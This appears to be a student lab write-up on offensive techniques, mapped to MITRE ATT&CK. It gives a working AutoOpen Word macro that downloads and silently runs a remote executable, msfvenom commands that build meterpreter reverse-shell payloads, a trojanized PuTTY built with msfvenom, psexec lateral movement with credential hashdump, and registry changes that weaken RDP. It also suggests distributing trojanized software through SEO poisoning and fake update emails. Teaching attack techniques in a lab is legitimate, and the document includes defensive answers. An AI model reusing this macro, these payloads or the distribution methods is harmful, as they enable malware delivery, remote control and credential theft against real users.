- [[Home]]
# Task 1: Macro Creation and Delivery
* **Objective:** Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.
## Macro writing
* Open Word and navigate to **View > Macros > View Macros**
* Enter "AutoOpen" as the Macro Name and click Create
* In the VBA editor, delete the default content and paste the provided macro code:
```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://YOUR_ACTUAL_IP:PORT/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```
**NOTE:** Insert your kali IP and port on line 10  
## VIDEO DEMO: Macro code paste in VBA  
https://github.com/user-attachments/assets/02e4aca2-d721-43f0-8881-7875ba2ec90b

Generate RAT and host it:<br>
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=6666 -f exe > RAT.exe
cd ~/Desktop
python3 -m http.server 8000
```
After the connection is set up, go to your Word macro tab and click the green arrow button.
## VIDEO DEMO: Macro execution and download
https://github.com/user-attachments/assets/1aa96476-b4f8-4428-9cb2-6ad193a68e25

Set up Metasploit listener:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.39
set LPORT 6666
exploit -j
```
After your listener is set up, repeat the steps for hosting the RAT. 
## VIDEO DEMO: Meterpreter session establishment

https://github.com/user-attachments/assets/f30c4a21-d52c-4305-9f33-47557a74b832

## Tech Journal Submission #1
### How does the macro achieve code execution?
* First it downloads using `MSXML2.XMLHTTP` to make an HTTP GET request to an attacker-controlled server and fetch a malicious executable in memory. Next it saves to disk using `ADODB.Stream` to write the downloaded binary to `%USERPROFILE%\Documents\launcher.exe`. It then verifies the file actually landed on disk before proceeding which makes the attack more reliable. Then it executes `WScript.Shell` to spawn `cmd /c` which runs the dropped executable. The `0` parameter hides the window so no console appears, and `False` means it doesn't wait for completion. The document returns to normal while the payload runs silently in the background.


| Step | Technique | ID |
|------|-----------|----|
Macro execution | Phishing: Spearphishing Attachment | T1566.001
Payload download | Ingress Tool Transfer | T1105
Execution via Office macro | User Execution: Malicious File | T1204.002
WScript.Shell execution | Command and Scripting Interpreter | T1059
Writing to Documents folder | Hide Artifacts | T1564

### Why is the "AutoOpen" macro name significant? 
* `AutoOpen` is a reserved VBA macro name that Microsoft Word recognizes and executes automatically when a document is opened
### What defensive measures can organizations implement to block macro-based attacks?
* Disable macros by default via Group Policy (Most effective) - Microsoft provides GPO settings to block all macros, allow only digitally signed macros, or disable macros without notification.
* Attack Surface Reduction (ASR) rules - Windows Defender ASR has specific rules that block Office applications from creating child processes, making executable content, and injecting into other processes
* Application whitelisting — Tools like Windows Defender Application Control (WDAC) or AppLocker can prevent `launcher.exe` from running from the Documents folder since that's not a standard executable location.

# Task 2: Backdoor an Executable 
* **Objective:** Add a backdoor to a legitimate Windows program that you’d use on a day-to-day basis , demonstrating how supply chain attacks and trojanized software can be used to maintain covert access.

## Download PuTTy on Windows
**Official Site:** https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html
* Save it to Desktop

## Transfer PuTTy to Kali
On Kali:
```
cd ~/Desktop
pip3 install uploadserver --break-system-packages
python3 -m uploadserver 8000
```
On Windows:
```
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\Users\champuser\Desktop\putty.exe"
```
## Inject a listener with msfvenom
On Kali:
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.39 LPORT=7777 -f exe -x ~/Desktop/putty.exe -k -o ~/Desktop/putty_bd.exe
```
### Key Flags to know
`-x` - use the real putty.exe as the template<br>
`-k` - keeps the original execution untouched to not disturb operability<br>
`-o` - output the backdoored binary

## Transfer Putty 
* kill uploadserver if it is still running
On Kali:
```
cd ~/Desktop
python3 -m http.server 8000
```
On Windows:
```
curl.exe http://10.0.17.39:8000/putty_bd.exe -o putty_bd.exe
```

## Set up a Metasploit listener 
On Kali:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.39
set LPORT 6666
exploit -j
```

## Execution 
on Windows:
```
.\putty_bd.exe
```
Verify that:
* PuTTy works
* Meterpreter session established

## VIDEO DEMO: Backdoor execution

https://github.com/user-attachments/assets/e9a83d13-dd46-433c-84cf-1203329f762c


### Notes
* I had an issue where I could not delete a corrupted backdoored PuTTY and ending the meterpreter session Kali did not help so I had to end the connection on the Windows side with this command:
```
Get-Process | Where-Object {$_.Path -like "*putty_bd*"} | Stop-Process -Force
```

## Tech Journal Submission #2

| Step | Technique | ID |
|------|-----------|----|
Trojanized legitimate software | Compromise Software Supply Chain | T1195.002
Binary padding/injection | Obfuscated Files: Binary Padding | T1027.001
Backdoor via legitimate software | Compromise Host Software Binary |T1554
Reverse shell callback | Non-Standard Port | T1571

### How this technique achieves persistence and evasion
* Backdoored executables achieve persistence by piggybacking on legitimate software that users install and trust. When an attacker takes a legitimate binary like PuTTY or WinSCP and injects a payload into it, it still runs like normal and executes every time it is opened. The payload may also be placed in a startup location. The payload maintains evasion because it doesn't change the binary structure of the executable, it still works as intended. It also is integrated into the core binary, not attached obviously to the end of the code. There is also the factor of known applications being less suspicious.

### Why is it difficult for antivirus software to detect backdoored executables? 
* Signature-based detection fails because the backdoored binary is structurally similar to the legitimate one.
* Heuristic detection is confused by the legitimate functionality. The program opens SSH connections, draws windows, handles user input which are all completely normal behaviors for PuTTY.

### How could an attacker distribute a backdoored executable at scale?
* Search engine optimization poisoning which manipulates search rankings so malicious download pages appear above the legitimate ones for queries like "download PuTTY Windows."
* Upload backdoored versions to third-party download sites like Softpedia, FileHippo, or similar aggregators that host mirrors of popular software.
* Send targeted emails to users of specific software with a link to a "critical security update" that delivers the backdoored binary.

### What is the risk of using unsigned or unverified software from third-party sources?
* No integrity
* No accountability 

# Task 3: Credential-Based Lateral Movement with PSExec
* **Objective:** Use stolen credentials with Metasploit's PSExec module to gain remote access to the target system and enumerate it using Meterpreter.
## Add registry key to Windows in terminal
```
REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

## Set up PSExec in Metasploit
* Before continuing, disable Windows firewall and defender if you have not already.
On Kali:
```
msfconsole -q

use exploit/windows/smb/psexec
set payload windows/x64/meterpreter/reverse_https

set RHOST <Window's IP>
set SMBUSER champuser
set SMBPASS <champuser's password>
set LHOST 10.0.17.39
set LPORT 8443
exploit
```
* **Note:** Port 8443 is a common HTTPS alternate port.
* Once the session is established you can run the commands

## DEMO VIDEO: Enumeration

https://github.com/user-attachments/assets/0bd235fb-9f3d-4872-a16f-9fc6a9f4bbb0


## Enumeration Commands

### ipconfig
* **Reveals:** Output revealed the host's IPv4 address (10.0.17.56), subnet mask, default gateway (10.0.17.2), and DNS server addresses. This gives an attacker the local subnet range to calculate adjacent hosts, and the DNS server IP as a high-value lateral movement target since DNS servers typically have elevated network access.
* **MITRE ATT&CK ID:** T1016 - System Network Configuration Discovery

### sysinfo
* **Reveals:** Hostname, OS version, architecture, system language, and logged-in domain. Tells an attacker what patches/exploits might apply, whether the system is domain-joined (high value target), and the system architecture for payload generation.
* **MITRE ATT&CK ID:** T1082 - System Information Discovery

### ps
* **Reveals:** All running processes, their PIDs, architecture, user context, and full path. Tells an attacker which security tools are running (AV, EDR), which processes to migrate into for privilege escalation, and what applications are in use.
* **MITRE ATT&CK ID:** T1057 - Process Discovery

### netstat -an
* **Reveals:** All active TCP/UDP connections, listening ports, and connection states. Tells an attacker what services are running, what other systems this machine is communicating with, and potential lateral movement targets.
* **MITRE ATT&CK ID:** T1049 - System Network Connections Discovery

### getprivs
* **Reveals:** Lists all Windows privileges currently enabled for the session such as `SeDebugPrivilege`, `SeImpersonatePrivilege`, and `SeTakeOwnershipPrivilege`. Tells an attacker exactly which privilege escalation techniques are available and whether token impersonation attacks are possible.
* **MITRE ATT&CK ID:** T1134 — Access Token Manipulation

### arp
* **Reveals:** The ARP cache reveals recently-communicated hosts including IP addresses and MAC addresses. Requiring no active scanning, it reads the local kernel's ARP table passively, generating zero network traffic. This makes it difficult to detect via network monitoring alone. The IP addresses exposed represent hosts this machine has recently communicated with and are therefore likely reachable lateral movement targets.
* **MITRE ATT&CK ID:** T1016 - System Network Configuration Discovery

### hashdump
* **Reveals:** Dumps all local user account password hashes from the SAM database including usernames and their NTLM hashes. Tells an attacker the credentials of every local account which can be cracked offline or used directly in pass-the-hash attacks against other machines on the network.
* **MITRE ATT&CK ID:** T1003.002 — OS Credential Dumping: SAM

### idletime
* **Reveals:** Shows how long the current user has been idle on the system. Tells an attacker whether the user is actively at their computer right now — a long idle time means the attacker can operate more freely without risk of the user noticing suspicious activity like mouse movement or new windows appearing.
* **MITRE ATT&CK ID:** T1033 — System Owner/User Discovery

### route
* **Reveals:** The full routing table including all network routes, interfaces and gateways. Reveals additional subnets the machine can reach that weren't visible in ipconfig, identifying potential pivot targets on isolated network segments.
* **MITRE ATT&CK ID:** T1016 — System Network Configuration Discovery

## Questions to answer
1. Why use `reverse_https` instead of `reverse_tcp`?
* `reverse_https` encrypts all traffic between the compromised machine and the C2 server using SSL/TLS, making the payload's network traffic look identical to normal HTTPS web browsing traffic. Network defenders and IDS/IPS systems inspecting traffic can't read the contents of the session. `reverse_tcp` sends everything in plaintext on a non-standard port, making it trivially easy for a network monitor to capture and read the Meterpreter communication stream, and far more likely to trigger firewall rules or IDS signatures.

2. Why is using a non-default port important for operational security? 
* Port 4444 is Metasploit's default LPORT and is one of the first things IDS signatures and firewall rules look for. Using a non-default port like 8443 blends the callback traffic into ports that are commonly used for legitimate services, making it significantly harder for automated detection systems to flag the connection.

3. Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why? 
* arp revealed the most valuable lateral movement information because it passively maps every other live host the compromised machine has recently communicated with — without sending a single new packet that could trigger IDS detection.

4. How does the getuid output confirm the stolen credential attack was successful?
* `getuid` returning `NT AUTHORITY\SYSTEM` confirms that the credentials provided to PSExec were valid and accepted by the target machine's SMB service, and that PSExec successfully leveraged those credentials to create and execute a service on the remote machine under the SYSTEM

# Task 4: RDP as Initial Access 
* **Objective:** Enable Remote Desktop Protocol on the target system and establish a graphical remote session using compromised credentials, demonstrating how attackers use RDP for hands-on-keyboard access and lateral movement.
On Windows in an elevated Powershell:
```
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name "fDenyTSConnections" -Value 0
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name "UserAuthentication" -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
```
Verify RDP is listening:
```
netstat -an | findstr 3389

# Expected output:
TCP    0.0.0.0:3389    0.0.0.0:0    LISTENING
```
Connect from Kali:
```
xfreerdp3 /u:champuser /p:[password] /v:10.0.17.56:3389 /dynamic-resolution /cert:ignore 
```
Flags to know:
- /u: — username
- /p: — password
- /v: — target IP
- /dynamic-resolution — allows window resizing

You should now have access to the windows machine!

## VIDEO DEMO: Remote Desktop
https://github.com/user-attachments/assets/f72a3de0-c471-40c4-875e-87d745c61f54

* **Note:** Somethinng about the default password was messing with my syntax so I just changed it on Windows. Otherwise, I could have used `/from-stdin` if I didn't want to/could not change the password.

### How RDP is used by threat actors
RDP is one of the most commonly abused protocols for initial access. Attackers scan the internet for systems with port 3389 exposed, then either brute-force weak credentials, use previously stolen credentials, or exploit RDP vulnerabilities directly. After gaining a foothold on one machine, attackers use RDP to move laterally across the network by leveraging harvested credentials to authenticate to other machines. RDP is particularly valuable for lateral movement because it provides a full desktop environment, blends in with legitimate administrator activity, and is allowed through most internal firewalls since IT teams use it for remote management. Threat actors frequently enable RDP on compromised machines as a persistent backdoor even if their initial malware payload is discovered and removed, RDP with a backdoor account provides continued access that looks like legitimate remote administration traffic.

### MITRE ATT&CK IDs
Step | Technique | ID
|-|-|-|
RDP for initial access | External Remote Services | T1133
RDP for lateral movement | Remote Services: Remote Desktop Protocol | T1021.001 
Enable RDP via registry | Modify Registry | T1112

### Questions to Answer
1. How does an RDP session differ from a Meterpreter session in terms of attacker capabilities?
* An RDP session gives the attacker a full interactive graphical desktop while Meterpreter is a command-line based post-exploitation framework that operates entirely in memory.

2. Why is RDP a preferred method for attackers who want to interact with a graphical environment? 
* RDP is built into every version of Windows by default, requires no additional tools to enable, and produces traffic that looks identical to legitimate remote administrator activity. It gives attackers access to GUI-only applications like internal web portals, database management tools, and custom business software that can't be interacted with from a command line.

3. What network monitoring indicators would suggest unauthorized RDP access?
* RDP connections from unusual source IPs 
* RDP connections at unusual hours 
* First-time RDP connections between machines that have never communicated via RDP before 
* Large data transfers during or after RDP sessions 
* RDP connections originating from non-admin workstations

4. How can organizations restrict RDP access to reduce the attack surface?
* Disable RDP entirely on machines that don't need it 
* Restrict RDP access with firewall rules
* Require Multi-Factor Authentication for RDP 
* Enable Network Level Authentication (NLA) 
* Change RDP from the default port 3389 
